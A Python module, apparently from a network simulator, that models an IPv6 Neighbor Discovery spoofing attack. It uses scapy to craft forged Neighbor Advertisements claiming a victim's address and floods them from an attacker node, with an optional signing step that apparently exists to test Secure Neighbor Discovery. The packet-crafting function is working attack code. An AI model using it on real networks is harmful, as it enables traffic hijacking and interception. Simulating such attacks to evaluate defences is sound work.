import time
import threading
from scapy.all import Ether, IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr
from simulation.core.topology import Node
from simulation.security.send import SEND

def craft_spoofed_na(attacker_mac: str, spoofed_ip: str) -> Ether:
    """Craft a fake Neighbor Advertisement claiming an IP belongs to the attacker's MAC."""
    pkt = (Ether(src=attacker_mac, dst="33:33:00:00:00:01") / # Multicast to all nodes
           IPv6(src=spoofed_ip, dst="ff02::1") /
           ICMPv6ND_NA(tgt=spoofed_ip, R=0, S=0, O=1) /
           ICMPv6NDOptDstLLAddr(lladdr=attacker_mac))
    return pkt

class NDSpoofer:
    """Simulates an attacker flooding spoofed Neighbor Advertisements."""
    def __init__(self, attacker_node: Node, target_ip: str, use_send: bool = False, cga_instance = None):
        self.attacker_node = attacker_node
        self.target_ip = target_ip
        self.use_send = use_send
        self.cga_instance = cga_instance
        self.is_running = False
        self._thread = None
        
    def start(self, interval: float = 0.5):
        self.is_running = True
        self._thread = threading.Thread(target=self._run_loop, args=(interval,), daemon=True)
        self._thread.start()
        
    def stop(self):
        self.is_running = False
        if self._thread:
            self._thread.join(timeout=2.0)
            
    def _run_loop(self, interval: float):
        # We need the attacker to have an IPv6 address for the packet source
        attacker_ip = self.attacker_node.ipv6_addresses[0] if self.attacker_node.ipv6_addresses else "fe80::99"
        
        while self.is_running:
            # Craft NA claiming we are the target_ip
            pkt = craft_spoofed_na(self.attacker_node.mac, self.target_ip)
            
            if self.use_send and self.cga_instance:
                # The attacker tries to sign it, but with their OWN key, 
                # which doesn't match the target_ip's CGA hash!
                send = SEND(self.cga_instance)
                pkt = send.sign_na_packet(pkt)
                
            self.attacker_node.send_packet(pkt)
            time.sleep(interval)
